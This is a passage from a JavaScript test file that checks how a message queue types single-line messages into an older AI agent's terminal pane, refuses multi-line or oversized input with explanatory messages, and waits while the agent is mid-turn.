  await new Promise((r) => setImmediate(r));
  const sent = await queue.send({ name: 'x', text: 'for whoever is there', by: SENDER, id: 'c1' });
  assert.equal(sent.sent, 'delivered');
  assert.deepEqual(await second, { id: 'c1', text: 'for whoever is there' });
});

test('a runner from before it collected is typed one line through its pane, and anything more is refused in words that say what to do', async () => {
  const { s, queue } = rig({ engine: 'codex', screen: 'codex ready\n> ' });
  assert.equal(linePromptState('codex ready\n> '), 'resting');
  assert.equal(linePromptState('codex ready\nthinking'), 'unknown');

  const two = await queue.send({ name: 'x', text: 'one\ntwo', by: SENDER });
  assert.equal(two.code, 'one_line');
  assert.match(two.message, /runs on .* in an image from before it could be sent more than one line: its prompt takes one line of at most 4,000 bytes\. Update this machine’s session image, or send one line\. Nothing was sent\./);
  assert.equal((await queue.send({ name: 'x', text: 'w'.repeat(ONE_LINE_MAX + 1), by: SENDER })).code, 'one_line');
  assert.deepEqual(s.typed, []);

  // One line, at its prompt: typed, and its TurnStarted is the confirmation.
  s.onSleep = () => {
    if (s.keys.includes('Enter')) s.submitAt = s.now;
  };
  const one = await queue.send({ name: 'x', text: '/a slash is only a word here', by: SENDER, interrupt: true });
  assert.equal(one.sent, 'delivered');
  assert.equal(one.interrupted, false);
  assert.match(one.message, /in an image from before its engine could be interrupted from here, so nothing was interrupted/);
  assert.deepEqual(s.typed, ['/a slash is only a word here']);
  assert.ok(!s.keys.includes('Escape'), 'Esc went to a line reader, which would print ^[');

  // Mid-turn it waits, and is typed when its TurnEnded says it is back.
  s.phase = 'working';
  s.screen = 'thinking';
  assert.equal((await queue.send({ name: 'x', text: 'next', by: SENDER })).why, 'working');
  s.phase = 'ready';
  await queue.drain('x');
  assert.deepEqual(s.typed.at(-1), 'next');
});
